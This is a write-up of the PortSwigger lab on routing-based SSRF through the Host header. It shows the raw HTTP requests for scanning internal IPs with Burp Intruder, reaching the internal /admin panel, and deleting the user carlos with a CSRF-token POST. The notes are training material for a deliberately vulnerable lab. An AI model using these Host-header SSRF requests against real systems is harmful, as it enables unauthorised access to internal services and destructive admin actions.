---
title: "Routing Based SSRF | PortSwigger"
description: >-
  Routing Based SSRF notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: globe
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Routing Based SSRF

### Routing-based SSRF

{% embed URL="https://portswigger.net/web-security/host-header/exploiting/lab-host-header-routing-based-SSRF" %}

**Description of lab**

This lab has a **SSRF type vulnerability based on routing**, exploitable via **cabecera Host**. /
The application relies on the value of the `Host` field to determine the destination of requests, allowing access to unexposed internal resources.

Objective:

* Access the internal administration panel hosted on an IP address of the `192.168.0.0/24` network
* Delete user **carlos**

**Observation initiale**

The `/admin` access point is not accessible from outside. /
However, the application relays requests according to the value of the `Host` field, allowing the request to be redirected to internal addresses.

**Step 1 – Internal Network Scan**

The following query is sent to **Intruder** to test internal IP addresses:

```http
GET /admin HTTP/2
Host: 192.168.0.X
```

⚠️ Important :

* Disable option **Update Host header** in Burp, otherwise attack fails.

<figure><img src="../../.gitbook/assets/{2B09BA49-05DD-4E1C-A851-5A650EFDF3C3}.png" alt=""><figcaption></figcaption></figure>

Outcome:

* The `192.168.0.221` address returns a response **HTTP 200**, indicating the presence of the internal administration panel.

<figure><img src="../../.gitbook/assets/{350C3618-8038-4523-9B3E-5E9CD07C20CE}.png" alt=""><figcaption></figcaption></figure>

**Step 2 – Access to the administration panel**

Once valid IP is identified, you directly target the admin panel:

```http
GET /admin/delete?username=carlos HTTP/2
Host: 192.168.0.221
```

The internal administration interface becomes accessible.

<figure><img src="../../.gitbook/assets/{DF27F02D-DD3C-43FF-BEAC-DF0A39126856}.png" alt=""><figcaption></figcaption></figure>

**Step 3 – Removal of the carlos user**

Delete requires a **POST** query with a valid CSRF token:

```http
POST /admin/delete HTTP/2
Host: 192.168.0.221

csrf=iWyb78rJxAsoblmARVtqSef6YOsKG0Ph&username=carlos
```

Outcome:

* The server responds with **302 Found**, confirming that the user **carlos** has been deleted.

<figure><img src="../../.gitbook/assets/{70F278BE-BBF2-4ABA-BF76-EB73C0EFB5B2}.png" alt=""><figcaption></figcaption></figure>
